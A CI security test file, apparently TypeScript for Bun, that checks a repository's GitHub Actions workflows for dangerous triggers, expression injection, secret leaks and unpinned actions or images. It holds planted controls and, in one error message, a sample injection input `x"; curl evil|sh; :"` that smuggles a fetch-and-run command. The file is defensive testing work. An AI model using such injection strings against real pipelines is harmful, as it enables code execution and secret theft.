	// Rule 7c — the TRIGGERS the neighbouring rule's own comment names as the
	// threat it cannot reach (P2-21 / GATE-45). `pull_request_target` runs with a
	// WRITE token and the base repo's secrets while checking out the FORK's code;
	// `workflow_run` does the same after another workflow completes. Either one
	// turns "least privilege" into a formality.
	test('no workflow uses pull_request_target or workflow_run', () => {
		const offenders: string[] = [];
		for (const { rel, src } of allWorkflows) {
			const triggers = workflowTriggers(src);
			for (const trigger of ['pull_request_target', 'workflow_run'])
				if (triggers.includes(trigger)) offenders.push(`${rel}: ${trigger}`);
		}
		expect(
			offenders,
			"`pull_request_target` and `workflow_run` run with a WRITE token and this repo's " +
				'secrets while executing code from a fork. Neither is needed by any job here.\n  ' +
				offenders.join('\n  '),
		).toEqual([]);
	});

	// Rule 7d — EXPRESSION INJECTION (P2-24 / GATE-46). A `${{ … }}` expression is
	// substituted into the script TEXT before the shell ever sees it, so an
	// attacker-chosen input becomes commands. Secrets and inputs reach a `run:`
	// through `env:`, where the runner sets them as shell VARIABLES.
	//
	// WIDENED 2026-09-26, both ways the nightly workflow made visible:
	//   - the job/step OUTPUT namespaces (`needs.<job>.outputs.*`, `steps.<id>.outputs.*`)
	//     are substituted exactly like an input, and nightly.yml hands a JSON verdict
	//     carrying advisory titles from a third-party feed from one job to the next —
	//     text nobody in this repo wrote. It reaches the `report` script through `env:`.
	//   - the LIST-ITEM spelling `- run: …` was invisible: the matcher anchored `run:`
	//     at line start, so `      - run: echo ${{ inputs.x }}` passed. Controls below.
	test('no run: line interpolates an input, a secret or a job/step output', () => {
		const steps = (text: string) => `on: push\njobs:\n  a:\n    steps:\n${text}\n`;
		const controls = [
			'      - run: echo ${{ inputs.x }}',
			'      - name: n\n        run: |\n          echo ${{ needs.check.outputs.summary }}',
			'      - name: n\n        run: echo "${{ steps.audit.outputs.rc }}"',
			'      - name: n\n        run: echo ${{ secrets.T }}',
			'      - "run": echo ${{ inputs.x }}',
			'      - {name: n, run: "echo ${{ inputs.x }}"}',
			"      - run: echo ${{ format('{0}', github.event.inputs.x) }}",
			'      - run: |\n          echo ${{\n          inputs.x }}',
			'      - run: echo ${{ INPUTS.x }}',
			"      - run: echo ${{ needs['a'].outputs.x }}",
			"      - run: echo ${{ github['event'].issue.title }}",
			'      - run: echo ${{ toJSON(steps) }}',
		];
		for (const control of controls) {
			expect(
				runInterpolations(steps(control)),
				`matcher control: \`${control}\` must be flagged, or this rule is vacuous`,
			).toHaveLength(1);
		}
		// ...and the sanctioned shape — through env:, read as a shell variable — is not.
		expect(
			runInterpolations(
				steps(
					'      - name: n\n        env:\n          RC: ${{ steps.audit.outputs.rc }}\n        run: exit "$RC"',
				),
			),
		).toEqual([]);
		const offenders: string[] = [];
		for (const { rel, src } of allWorkflows) {
			for (const hit of runInterpolations(src)) offenders.push(`${rel}:${hit}`);
		}
		expect(
			offenders,
			'A `${{ … }}` expression inside `run:` is substituted into the SCRIPT TEXT: an input ' +
				'like `x"; curl evil|sh; :"` becomes commands. Pass it through `env:` and read the ' +
				`shell variable instead.\n  ${offenders.join('\n  ')}`,
		).toEqual([]);
	});

	// Rule 7e — an `environment:` GitHub can AUTO-CREATE has no protection rules,
	// so the manual approval CI.md relies on would exist only as an unexecuted UI
	// step (P2-24 / GATE-46).
	test('no job names its environment straight from an input', () => {
		const offenders: string[] = [];
		for (const { rel, src } of allWorkflows)
			for (const [id, job] of workflowJobs(src))
				if (namesEnvironmentFromInput(job)) offenders.push(`${rel} job '${id}'`);
		const controls = ['"${{ inputs.target }}"', '{name: "${{ github.event.inputs.target }}"}'];
		for (const control of controls)
			for (const job of workflowJobs(
				`on: push\njobs:\n    a: {"environment": ${control}}\n`,
			).values())
				expect(namesEnvironmentFromInput(job), control).toBe(true);
		expect(
			offenders,
			'`environment: ${{ inputs.x }}` AUTO-CREATES the named environment with NO protection ' +
				'rules when it does not exist yet. Map the input to an enumerated set of ' +
				`configured environments instead.\n  ${offenders.join('\n  ')}`,
		).toEqual([]);
	});

	// Rule 8b — THE PARKED TIER CANNOT ROT BEHIND THE LIVE ONE (P2-24 / CARRY-12).
	// Dependabot's github-actions ecosystem scans `.github/workflows` ONLY, so
	// `.github/workflows-selfhosted/` receives no update PRs at all: on activation
	// day its pins would be older than everything around them. Config cannot fix
	// that — GitHub does not scan the directory — so the gate is that any action
	// used in BOTH places carries the SAME SHA. Dependabot bumps the live copy;
	// this makes forgetting the parked copy a red build instead of a surprise.
	test('an action used in both tiers is pinned to the same SHA', () => {
		const pins = new Map<string, Map<string, string[]>>();
		for (const { rel, src } of allWorkflows) {
			for (const match of src.matchAll(/uses:\s*([\w./-]+)@([0-9a-f]{40})/g)) {
				const action = match[1] as string;
				const sha = match[2] as string;
				const byAction = pins.get(action) ?? new Map<string, string[]>();
				byAction.set(sha, [...(byAction.get(sha) ?? []), rel]);
				pins.set(action, byAction);
			}
		}
		// Anti-vacuity: the scan must actually see both tiers.
		expect(pins.size).toBeGreaterThan(3);
		expect(pins.has('actions/checkout')).toBe(true);

		const split: string[] = [];
		for (const [action, byAction] of pins) {
			if (byAction.size < 2) continue;
			const detail = [...byAction.entries()]
				.map(([sha, files]) => `${sha.slice(0, 12)} in ${files.join(', ')}`)
				.join(' | ');
			split.push(`${action}: ${detail}`);
		}
		expect(
			split,
			'The same action is pinned to different SHAs in different workflows. The parked ' +
				'self-hosted tier gets no Dependabot PRs, so a live-tier bump must be carried ' +
				`across by hand — that is what this catches.\n  ${split.join('\n  ')}`,
		).toEqual([]);
	});

	// Rule 11 — THE ISOLATED PACKAGES ARE ACTUALLY MEASURED (P2-23 / GATE-43).
	// hermetic.sh's own diagnostic greps `$dir/bunfig.toml` to print the threshold
	// that failed. For publication/site_builder that file did not exist: the
	// package's coverage was measured by NOTHING while its sibling held 0.8, and
	// the same script asserted eleven lines apart both that it had no bunfig and
	// that "Both daemons set coverageThreshold in their bunfig.toml". A comment
	// cannot be the thing that keeps two facts in step.
	test('every isolated daemon package MEASURES coverage, and the script says which enforce', () => {
		// Every package must at least MEASURE. Enforcement differs today and that
		// difference has to be written down, because the previous state was a
		// script asserting two contradictory things eleven lines apart while one
		// package's coverage was measured by nothing.
		// Anti-vacuity AT the corpus: site_builder, server_api/v2, host_agent. A
		// derivation that finds fewer has gone blind, and every loop below would
		// pass over nothing.
		expect(
			DAEMON_PACKAGES.length,
			'the daemon-package derivation (PACKAGES with a bunfig.toml) found too few packages',
		).toBeGreaterThanOrEqual(3);
		const enforcing: string[] = [];
		const reportingOnly: string[] = [];
		for (const pkg of DAEMON_PACKAGES) {
			const path = join(repoRoot, pkg, 'bunfig.toml');
			const bunfig = readFileSync(path, 'utf8');
			expect(bunfig, `${pkg} does not even measure coverage`).toMatch(/^\s*coverage\s*=\s*true/m);
			// A `coverageThreshold` in a COMMENT is not a threshold.
			const declares = /^\s*coverageThreshold\s*=/m.test(bunfig);
			(declares ? enforcing : reportingOnly).push(pkg);
			if (!declares) continue;
			const lines = Number(bunfig.match(/lines\s*=\s*([\d.]+)/)?.[1] ?? 0);
			const functions = Number(bunfig.match(/functions\s*=\s*([\d.]+)/)?.[1] ?? 0);
			// A floor of zero enforces nothing while looking like a gate.
			expect(lines, `${pkg} lines threshold is not a floor`).toBeGreaterThanOrEqual(0.8);
			expect(functions, `${pkg} functions threshold is not a floor`).toBeGreaterThanOrEqual(0.8);
			// An ignore pattern is an exemption from that floor: none may reach src/.
			const ignoreDecl = bunfig.match(
				/^\s*coveragePathIgnorePatterns\s*=\s*(\[[\s\S]*?\]|"[^"]*"|'[^']*')/m,
			);
			const ignored = ignoreDecl
				? [...ignoreDecl[1]!.matchAll(/["']([^"']*)["']/g)].map((m) => m[1]!)
				: [];
			for (const pattern of ignored) {
				const glob = new Bun.Glob(pattern);
				const hitsSrc =
					pattern.includes('src') ||
					['src/index.ts', 'src/a/b.ts', `${pkg}/src/index.ts`].some((p) => glob.match(p));
				expect(hitsSrc, `${pkg} coveragePathIgnorePatterns '${pattern}' exempts src/`).toBe(false);
			}
		}
		expect(enforcing, 'server_api/v2 must keep enforcing 0.8').toContain(
			'publication/server_api/v2',
		);
		// host_agent is born enforcing: its plan's global constraint states that the
		// site_builder reporting-only exemption is NOT inherited.
		expect(enforcing, 'host_agent must enforce coverageThreshold from day one').toContain(
			'publication/host_agent',
		);
		// site_builder reports but does not enforce YET (three route modules at
		// 0.00% functions, measured 2026-08-31). When that is fixed and a threshold
		// lands, this expectation flips — deliberately, in the same commit.
		expect(reportingOnly).toEqual(['publication/site_builder']);
	});

	test('hermetic.sh does not claim a package lacks the bunfig it greps', () => {
		// The exact contradiction this rule was written for: the script said
		// site_builder "has NO bunfig.toml at all" while its diagnostic grepped
		// that path and another comment said both daemons set a threshold.
		const script = readFileSync(join(repoRoot, 'scripts/ci/hermetic.sh'), 'utf8');
		expect(script).not.toMatch(/publication\/site_builder has NO bunfig\.toml/);
		// If it greps a package's bunfig, that bunfig must exist.
		if (script.includes('$dir/bunfig.toml')) {
			for (const pkg of DAEMON_PACKAGES) {
				expect(existsSync(join(repoRoot, pkg, 'bunfig.toml')), `${pkg}`).toBe(true);
			}
		}
	});

	// Rule 11b — EVERY LOCKED PACKAGE WE RUN HAS A DEPENDABOT ENTRY. Dependabot does
	// not discover packages: a directory left out of .github/dependabot.yml is a
	// lockfile nobody proposes bumps for, and "dependencies default to the latest
	// stable version" decays in silence. Held for the root and every DERIVED daemon
	// package, so the next daemon cannot land without its updater.
	test('the root and every isolated daemon package have their own Dependabot bun entry (rule 11b)', () => {
		const bunDirectories = (yaml: string): string[] =>
			[...yaml.matchAll(/^\s*- package-ecosystem: bun\s*\n\s+directory: "([^"]+)"/gm)].map(
				(m) => m[1] as string,
			);
		// Positive control: the reader sees a bun entry and ignores another ecosystem's.
		expect(
			bunDirectories(
				'  - package-ecosystem: bun\n    directory: "/a/b"\n  - package-ecosystem: pip\n    directory: "/docs"\n',
			),
		).toEqual(['/a/b']);
		const declared = bunDirectories(read('.github/dependabot.yml'));
		const missing = ['.', ...DAEMON_PACKAGES]
			.map((root) => (root === '.' ? '/' : `/${root}`))
			.filter((dir) => !declared.includes(dir));
		expect(
			missing,
			'.github/dependabot.yml: a locked package with no `bun` entry gets no update PRs — its lockfile only ever ages',
		).toEqual([]);
	});

	// Rule 12 — A TIER'S PROMISES ARE KEPT BY CODE, NOT BY COMMENTS
	// (P2-22 / GATE-06). hermetic.sh's tripwire list said
	// "parity_baseline_tripwire skips 5 legs behind DEDALO_PARITY_DRIFT" while
	// nothing in the repository ever set that key — so the legs RAN, on a runner
	// whose DB_PORT is deliberately closed, and every DB-backed parity gate died
	// at module scope for the ratchet to report as NEW PARITY REDS. A red nobody
	// can attribute is a gate that has stopped reporting. It was masked only
	// because lint was red and ran first.
	test('every env key hermetic.sh CLAIMS to set is actually exported', () => {
		const script = readFileSync(join(repoRoot, 'scripts/ci/hermetic.sh'), 'utf8');
		// Keys the script's own prose names as gating a skip or a mode.
		// DEDALO_VENDOR_DATED_CHECKS (2026-09-26): drops the calendar legs of
		// vendor_advisory_tripwire on the push gate — rule 17 holds its value and home.
		const promised = ['DEDALO_PARITY_DRIFT', 'DEDALO_VENDOR_DATED_CHECKS'];
		for (const key of promised) {
			expect(script, `hermetic.sh names ${key} but never sets it`).toMatch(
				new RegExp(`^\\s*(?:export\\s+)?${key}=`, 'm'),
			);
		}
	});

	test('a key that gates a skip is READ where the gate claims', () => {
		// Anti-vacuity for the rule above: setting a key nothing reads would satisfy
		// it while changing nothing.
		const gate = readFileSync(join(repoRoot, 'test/unit/parity_baseline_tripwire.test.ts'), 'utf8');
		expect(gate).toContain('DEDALO_PARITY_DRIFT');
		expect(gate, 'the skip must be driven by the key, not by a constant').toMatch(
			/process\.env\.DEDALO_PARITY_DRIFT/,
		);
		const vendor = readFileSync(
			join(repoRoot, 'test/unit/vendor_advisory_tripwire.test.ts'),
			'utf8',
		);
		expect(
			vendor,
			'hermetic.sh sets DEDALO_VENDOR_DATED_CHECKS=0 to drop the calendar legs; the gate must READ it, or the key changes nothing and the push gate stays date-dependent',
		).toMatch(/process\.env\.DEDALO_VENDOR_DATED_CHECKS/);
	});

	test('anti-vacuity: the permissions matchers fire on the shapes they forbid', () => {
		// Without these controls the two rules above are "this list is empty" over
		// a corpus that happens to be clean today.
		const blanket = 'permissions: write-all\n';
		expect(/write-all/.test(blanket)).toBe(true);
		const pushRights = 'permissions:\n  contents: write\n';
		expect(/^\s*contents:\s*write\s*$/m.test(pushRights)).toBe(true);
		expect(/^\s*contents:\s*write\s*$/m.test('permissions:\n  contents: read\n')).toBe(false);

		// Rule 7b through its REAL checker (RCY-404): job-level shapes the top-level-only
		// reading passed. Each planted workflow keeps a clean top-level block, so only
		// the job-level read can refuse it.
		const workflow = (job: string) =>
			`name: planted\npermissions:\n  contents: read\n\njobs:\n  first:\n    runs-on: ubuntu-latest\n    steps:\n      - run: true\n\n  build:\n    runs-on: ubuntu-latest\n${job}    steps:\n      - run: true\n`;
		const refused = (job: string) => blanketWriteFaults('planted.yml', workflow(job)).faults;
		expect(refused('    permissions: write-all\n')).toEqual([
			'planted.yml build: permissions grants write-all',
		]);
		expect(refused('    permissions:\n      contents: write\n')).toEqual([
			'planted.yml build: contents: write — push rights for a job that reads',
		]);
		expect(refused('    permissions: { contents: write }\n')).toHaveLength(1);
		expect(refused('    permissions:\n      contents: read\n      packages: write\n')).toEqual([
			'planted.yml build packages: write — not in WRITE_SCOPE_ALLOWANCES (add it with its reason)',
		]);
		expect(refused('    permissions: ${{ inputs.perms }}\n')).toHaveLength(1);
		// Every KEY SPELLING GitHub reads as `permissions` (quoted, spaced, explicit-key,
		// an alias) is the same grant: the census reads the parsed workflow, not a spelling.
		for (const key of ['"permissions"', "'permissions'", 'permissions ', '? permissions\n    ']) {
			expect(refused(`    ${key}: write-all\n`), key).toEqual([
				'planted.yml build: permissions grants write-all',
			]);
			expect(refused(`    ${key}:\n      contents: write\n`), key).toEqual([
				'planted.yml build: contents: write — push rights for a job that reads',
			]);
		}
		expect(
			blanketWriteFaults(
				'planted.yml',
				'"permissions": write-all\njobs:\n  build:\n    steps: []\n',
			).faults,
		).toEqual(['planted.yml (top-level): permissions grants write-all']);
		expect(
			refused('    permissions: &p\n      contents: read\n  other:\n    permissions: *p\n'),
		).toEqual([]);
		expect(
			blanketWriteFaults(
				'planted.yml',
				'permissions: &w write-all\njobs:\n  build:\n    permissions: *w\n    steps: []\n',
			).faults,
		).toEqual([
			'planted.yml (top-level): permissions grants write-all',
			'planted.yml build: permissions grants write-all',
		]);
		// A reusable-workflow CALL is a job too: its `permissions` caps the called workflow's token.
		expect(
			blanketWriteFaults(
				'planted.yml',
				'permissions: {}\njobs:\n  call:\n    uses: ./.github/workflows/x.yml\n    "permissions": write-all\n',
			).faults,
		).toEqual(['planted.yml call: permissions grants write-all']);
		// Values the reader cannot interpret are FAULTS: an unknown level, a non-string /
		// non-map value, an empty key, a non-map job or `jobs`.
		expect(refused('    permissions:\n      contents: admin\n')).toHaveLength(1);
		expect(refused('    permissions: [write-all]\n')).toHaveLength(1);
		expect(refused('    permissions:\n')).toHaveLength(1);
		expect(refused('    permissions: true\n')).toHaveLength(1);
		expect(refused('    permissions:\n      contents: ${{ inputs.level }}\n')).toHaveLength(1);
		expect(
			blanketWriteFaults('planted.yml', 'permissions: {}\njobs: write-all\n').faults,
		).toHaveLength(1);
		expect(
			blanketWriteFaults('planted.yml', 'permissions: {}\njobs:\n  build: write-all\n').faults,
		).toHaveLength(1);
		expect(blanketWriteFaults('planted.yml', 'permissions: [\n').faults).toHaveLength(1);
		// A job header with a trailing comment, as the FIRST job (the shape a line reader
		// dropped with the `jobs:` preamble), is still a job.
		expect(
			blanketWriteFaults(
				'planted.yml',
				'permissions:\n  contents: read\njobs:\n  build: # one job\n    permissions: write-all\n    steps:\n      - run: true\n',
			).faults,
		).toHaveLength(1);
		// No allowance reaches the two blanket shapes, even for a listed holder.
		const listed = { 'planted.yml build contents': 'x', 'planted.yml build *': 'x' };
		expect(
			blanketWriteFaults('planted.yml', workflow('    permissions: write-all\n'), listed).faults,
		).toHaveLength(1);
		expect(
			blanketWriteFaults(
				'planted.yml',
				workflow('    permissions:\n      contents: write\n'),
				listed,
			).faults,
		).toHaveLength(1);
		// ...the same scope is accepted once listed for THAT holder, and a read-only job is clean.
		expect(
			blanketWriteFaults('planted.yml', workflow('    permissions:\n      packages: write\n'), {
				'planted.yml build packages': 'x',
			}),
		).toEqual({ faults: [], writes: ['planted.yml build packages'] });
		expect(refused('    permissions:\n      actions: read\n')).toEqual([]);
		// ...and the real corpus parses: every job-level block is attributed, and the
		// listed job-level writes are actually SEEN (not vacuously equal by reading nothing).
		const realWrites = allWorkflows.flatMap(({ rel, src }) => blanketWriteFaults(rel, src).writes);
		expect(realWrites.filter((k) => !k.includes(TOP_LEVEL)).length).toBeGreaterThan(0);
		expect(allWorkflows.flatMap(({ rel, src }) => blanketWriteFaults(rel, src).faults)).toEqual([]);

		// RULE 7c / 11 / 17 / 5 read the PARSED workflow (RCZ-297): every spelling GitHub
		// honours must be seen on BOTH secret-bearing workflows. The line readers these
		// replaced answered "no such trigger" to all but the first.
		for (const file of [SECRET_WORKFLOW, NIGHTLY_SECRET_WORKFLOW]) {
			const real = read(join('.github', 'workflows', file));
			const body = (on: string): string => {
				const mutated = real.replace(/^on:\n(?:(?: .*)?\n)+/m, `${on}\n\n`);
				expect(mutated === real, `${file}: the on: block was not replaced`).toBe(false);
				return mutated;
			};
			for (const trigger of ['pull_request_target', 'workflow_run'])
				for (const on of [
					`on:\n  ${trigger}:\n  workflow_dispatch:`,
					`on:\n  "${trigger}":\n  workflow_dispatch:`,
					`on:\n  '${trigger}':\n  workflow_dispatch:`,
					`on:\n  ${trigger} :\n  workflow_dispatch:`,
					`on:\n    ${trigger}:\n    workflow_dispatch:`,
					`on: [workflow_dispatch, ${trigger}]`,
					`on: {workflow_dispatch: , ${trigger}: }`,
					`on: ${trigger}`,
					`"on":\n  - workflow_dispatch\n  - ${trigger}`,
				]) {
					const planted = body(on);
					expect(workflowTriggers(planted), `${file} ${on}`).toContain(trigger);
					const carved = secretReferenceFaults(
						file,
						planted,
						secretCarveOuts(declaredSecretNames(loadImageRegistries())),
					);
					expect(carved.join('\n'), `${file} ${on}`).toContain(`triggered by \`${trigger}\``);
					if (file === NIGHTLY_SECRET_WORKFLOW)
						expect(nightlyFaults(planted, read('scripts/ci/hermetic.sh')).join('\n'), on).toContain(
							`triggered by \`${trigger}\``,
						);
				}
			// ...and an `on:` nobody can read is never "no forbidden trigger".
			expect(() => workflowTriggers(body('on:'))).toThrow('unreadable');
		}
		// Rule 5: a runner named by a list, a block list, a custom label, a matrix value.
		for (const runsOn of [
			'"runs-on": self-hosted',
			'runs-on:\n      - self-hosted',
			'runs-on: {group: museum, labels: [dedalo-mac]}',
			'runs-on: ${{ matrix.host }}\n    strategy: {matrix: {include: [{host: dedalo-mac}]}}',
			'runs-on: ${{ vars.RUNNER }}',
			'runs-on: macos-dedalo',
			'runs-on: ubuntu-museum',
			'runs-on: ${{ matrix.h }}\n    strategy: {matrix: {include: [{h: ubuntu-latest}, {h: [self-hosted]}]}}',
			'runs-on: ${{ matrix.h }}\n    strategy: {matrix: {include: [{h: ubuntu-latest}, {h: {group: museum}}]}}',
			'runs-on: ${{ matrix.h }}\n    strategy: {matrix: {h: [ubuntu-latest], include: "${{ fromJSON(vars.X) }}"}}',
			'uses: someone/else/.github/workflows/x.yml@v1',
			'steps: []',
		])
			expect(
				foreignRunners(`on: push\njobs:\n  a:\n    ${runsOn}\n`).length,
				runsOn,
			).toBeGreaterThan(0);
		expect(foreignRunners('on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n')).toEqual([]);
	});

	// Rule 8 — supply chain. A tag is mutable; a SHA is the thing we reviewed.
	test('every action is pinned to a commit SHA, never a moving tag', () => {
		const offenders: string[] = [];
		let seen = 0;
		for (const { rel, src } of allWorkflows) {
			for (const value of valuesOfKey(parseWorkflow(src), 'uses')) {
				seen++;
				// Local (`./…`) and container (`docker://…`) references are not fetched from
				// a third-party repo at run time; everything else is `owner/repo@ref`.
				if (value.startsWith('./') || value.startsWith('docker://')) continue;
				const at = value.lastIndexOf('@');
				const pin = at === -1 ? '' : value.slice(at + 1);
				if (!/^[0-9a-f]{40}$/.test(pin)) offenders.push(`${rel}: uses: ${value}`);
			}
		}
		expect(seen).toBeGreaterThanOrEqual(30);
		expect(
			offenders,
			'A GitHub action referenced by tag (`@v5`) runs whatever commit that tag points at TODAY — the action owner, or anyone who compromises that account, can repoint it. Pin the 40-hex SHA and keep the version in a trailing comment (`uses: actions/checkout@fbc6f39… # v5`); Dependabot updates both. .github/workflows-selfhosted/deploy.yml hands one of these an SSH deploy key:',
		).toEqual([]);
	});

	/**
	 * Rule 9 — every `github/codeql-action/*` step is pinned to ONE SHA.
	 *
	 * `init` and `analyze` are two paths inside one repo and MUST come from the same
	 * release: init writes the database that analyze reads, and a major-version split
	 * fails the run. Dependabot cannot see that — it models each action PATH as its own
	 * dependency, so on 2026-08-03 it opened a PR (#77) bumping `analyze` to v4.37.4
	 * while leaving `init` on the v3 SHA. The PR's own CodeQL job went red, which is the
	 * lucky case; the unlucky one is a green-looking half-upgrade nobody reads.
	 *
	 * Dependabot will propose the same split every time codeql-action releases, so this
	 * has to be mechanical: whoever takes that PR gets a red gate here until both lines
	 * move together.
	 */
	// Rule 11 (2026-08-25) — FORK SAFETY: the executed tier references NO secret.
	// dedalia-org/dedalo is PUBLIC. GitHub withholds secrets from fork-PR
	// `pull_request` runs, but that protection is one trigger edit away
	// (`pull_request_target` hands them back alongside the fork's code), and a
	// hosted test tier NEEDS no secret: its Postgres service password is a
	// throwaway the workflow hardcodes. `${{ secrets.X }}` stays legal in
	// .github/workflows-selfhosted/, which GitHub does not execute and where the
	// private mirror supplies the values.
	//
	// THE ONE CARVE-OUT (2026-10-09): the publish job of image-release.yml pushes the
	// official image to registries that cannot be reached with the run's own token
	// (Docker Hub has no OIDC push federation; the gitdedalo registry needs a robot
	// token). Legal only inside the job declaring `environment: image-release`, only
	// for names engineering/image_registries.json declares, and only while that
	// workflow has no pull_request / pull_request_target / workflow_run / schedule
	// trigger — each condition has a planted control below.
	//
	// THE SECOND CARVE-OUT (2026-10-10): the `full_gate` job of nightly.yml fetches the
	// internal remote's master (gitdedalo) over SSH to run the full gate on it — the
	// nightly home of the db/instance tiers the pre-push hook no longer runs on an
	// internal push (rule 20). A deploy key cannot be anything but a secret. Legal only in
	// that ONE job, only while it declares `environment: gitdedalo-nightly` (deployment
	// branches: master only — owner setup, engineering/CI.md), only for the three
	// GITDEDALO_* names, and only while nightly.yml is triggered by nothing but
	// schedule / workflow_dispatch (no push, no PR, no workflow_run: fork or pushed code
	// never runs beside it). Each condition has a planted control below.
	//
	// Matched as the EXPRESSION, not a bare substring, so these files stay free to
	// DISCUSS the posture in their headers — the same courtesy rule 5 extends to
	// the phrase "self-hosted".
	test('no .github/workflows/ file references a secret, except the two environment-bound carve-outs (rule 11)', () => {
		const declared = declaredSecretNames(loadImageRegistries());
		const carveOuts = secretCarveOuts(declared);
		// Anti-vacuity: the allowlist is read from the list, and each carve-out is in use.
		expect(declared.length).toBeGreaterThanOrEqual(2);
		const release = read(join('.github', 'workflows', SECRET_WORKFLOW));
		expect(secretReferences(parseWorkflow(release)).length).toBeGreaterThanOrEqual(2);
		const nightly = read(join('.github', 'workflows', NIGHTLY_SECRET_WORKFLOW));
		expect([...new Set(secretReferences(parseWorkflow(nightly)))].sort()).toEqual(
			[...NIGHTLY_SECRETS].sort(),
		);
		const offenders = workflowFiles.flatMap((file) =>
			secretReferenceFaults(file, read(join('.github', 'workflows', file)), carveOuts),
		);
		expect(
			offenders,
			'A secret reference in the EXECUTED tier of a public repo is a standing invitation: one trigger change and fork-PR code runs with it populated. A test tier needs none — hardcode the throwaway service password, and put anything genuinely secret in .github/workflows-selfhosted/ for the private mirror. The ONLY exceptions are the environment-bound publish job of image-release.yml (names from engineering/image_registries.json) and the environment-bound full_gate job of nightly.yml (the GITDEDALO_* names):',
		).toEqual([]);

		// Controls — each way out of the carve-out must be seen.
		const name = declared[0] as string;
		const planted = (from: string | RegExp, to: string): string[] => {
			const mutated = release.replace(from, to);
			expect(mutated === release, `control did not apply: ${String(from)}`).toBe(false);
			return secretReferenceFaults(SECRET_WORKFLOW, mutated, carveOuts);
		};
		// (a) a declared secret in ANOTHER workflow
		expect(
			secretReferenceFaults(
				'ci.yml',
				`jobs:\n  x:\n    environment: ${SECRET_ENVIRONMENT}\n    env:\n      A: \${{ secrets.${name} }}\n`,
				carveOuts,
			),
		).toHaveLength(1);
		// (b) in ANOTHER job of the release workflow (the plan job holds no environment)
		expect(
			planted(/^( {10}INPUT_CHANNEL: .*)$/m, `$1\n          LEAK: \${{ secrets.${name} }}`).join(),
		).toContain("job 'plan'");
		// (c) an UNDECLARED name in the right job
		expect(
			planted(/^( {10}RUN_ID: .*)$/m, '$1\n          OTHER: ${{ secrets.NPM_TOKEN }}').join(),
		).toContain("'NPM_TOKEN' is not declared");
		// (d) a forbidden trigger added to the release workflow
		expect(
			planted(/^ {2}workflow_dispatch:$/m, '  pull_request:\n  workflow_dispatch:').join(),
		).toContain('`pull_request`');
		expect(
			planted(
				/^ {2}workflow_dispatch:$/m,
				'  schedule:\n    - cron: "1 1 * * *"\n  workflow_dispatch:',
			).join(),
		).toContain('`schedule`');
		// (e) the environment removed from the publish job
		expect(planted(/^ {4}environment: image-release\n/m, '').join()).toContain("job 'publish'");
		// (f) a non-plain secret expression is still a reference
		expect(secretReferences({ a: "${{ secrets[format('{0}', x)] }}" })).toEqual(['?']);
		// (f2) an expression over several lines, after a tab, or in capitals is still one, in
		// the header and in any job; and `secrets: inherit` hands over every secret.
		for (const value of [
			`|-\n            \${{\n            secrets.${name}\n            }}`,
			`"\${{\\tsecrets.${name} }}"`,
			`\${{ SECRETS.${name} }}`,
		]) {
			expect(
				planted(/^( {10}INPUT_CHANNEL: .*)$/m, `$1\n          LEAK: ${value}`).join(),
				value,
			).toContain("job 'plan'");
			expect(planted(/^jobs:$/m, `env:\n          LEAK: ${value}\njobs:`).join(), value).toContain(
				`secret '${name}' outside any job`,
			);
		}
		expect(
			planted(/^jobs:$/m, 'jobs:\n  call:\n    uses: ./x.yml\n    secrets: inherit').join(),
		).toContain("job 'call'");

		// Controls on the nightly carve-out.
		const plantedNightly = (from: string | RegExp, to: string): string[] => {
			const mutated = nightly.replace(from, to);
			expect(mutated === nightly, `control did not apply: ${String(from)}`).toBe(false);
			return secretReferenceFaults(NIGHTLY_SECRET_WORKFLOW, mutated, carveOuts);
		};
		// (g) a GITDEDALO secret in ANOTHER job of nightly.yml (check runs the audit)
		expect(
			plantedNightly(
				/^( {10}WARN_DAYS: .*)$/m,
				'$1\n          LEAK: ${{ secrets.GITDEDALO_DEPLOY_KEY }}',
			).join(),
		).toContain("job 'check'");
		// (h) the environment removed from full_gate
		expect(plantedNightly(/^ {4}environment: gitdedalo-nightly\n/m, '').join()).toContain(
			"job 'full_gate'",
		);
		// (i) an undeclared name in full_gate
		expect(
			plantedNightly(
				/^( {10}GITDEDALO_URL: .*)$/m,
				'$1\n          OTHER: ${{ secrets.NPM_TOKEN }}',
			).join(),
		).toContain("'NPM_TOKEN' is not declared");
		// (j) a push / pull_request / any other trigger on nightly.yml
		for (const trigger of ['push', 'pull_request', 'issue_comment'])
			expect(
				plantedNightly(/^ {2}workflow_dispatch:$/m, `  ${trigger}:\n  workflow_dispatch:`).join(),
			).toContain(`\`${trigger}\``);
		// (k) the release names are NOT legal in the nightly, nor the nightly's in the release
		expect(
			plantedNightly(
				/^( {10}GITDEDALO_URL: .*)$/m,
				`$1\n          X: \${{ secrets.${name} }}`,
			).join(),
		).toContain('is not declared');
		expect(
			planted(
				/^( {10}RUN_ID: .*)$/m,
				'$1\n          X: ${{ secrets.GITDEDALO_DEPLOY_KEY }}',
			).join(),
		).toContain("'GITDEDALO_DEPLOY_KEY' is not declared");
	});

	// Rule 12 (2026-08-25) — container images are DIGEST-pinned. Rule 8 above
	// inspects only `uses:` lines, so a `services:` (or `container:`) image was
	// invisible to it — and that is rule 8's own threat with MORE reach: the
	// container shares the runner with the checkout, and a tag is repointable by
	// its publisher at any time. security.yml:42-44 already digest-pins the
	// gitleaks image by hand for exactly this stated reason; this makes the
	// convention a gate. Binds both tiers, like rule 8.
	//
	// The INLINE `container: <ref>` spelling (2026-09-26) is the same image under the
	// other key GitHub accepts, and the tiers are moving into the CI image: a
	// `container: ghcr.io/dedalia-org/dedalo-ci:latest` would have passed a scan that
	// only read `image:` lines. The mapping form (`container:` + `image:` below it) is
	// already covered by the image: scan.
	test('every workflow image: (and inline container:) is pinned by digest, never a tag', () => {
		const imageRefs = (src: string): string[] => [
			...[...src.matchAll(/^\s*image:\s*(\S+)/gm)].map((m) => m[1] as string),
			...[...src.matchAll(/^\s*container:[ \t]*([^\s#]+)/gm)].map((m) => m[1] as string),
		];
		// Controls: the inline tag is seen, the mapping form defers to its image: line.
		expect(imageRefs('    container: ghcr.io/x/y:latest\n')).toEqual(['ghcr.io/x/y:latest']);
		expect(imageRefs(`    container:\n      image: a@sha256:${'0'.repeat(64)}\n`)).toHaveLength(1);
		const offenders: string[] = [];
		for (const { rel, src } of allWorkflows) {
			for (const image of imageRefs(src)) {
				if (!/@sha256:[0-9a-f]{64}$/.test(image)) offenders.push(`${rel}: image: ${image}`);
			}
		}
		expect(
			offenders,
			'A workflow image referenced by tag runs whatever its publisher points that tag at TODAY, on the same runner as the checkout. Pin the digest and keep the human-readable version in a trailing comment — the security.yml gitleaks precedent:',
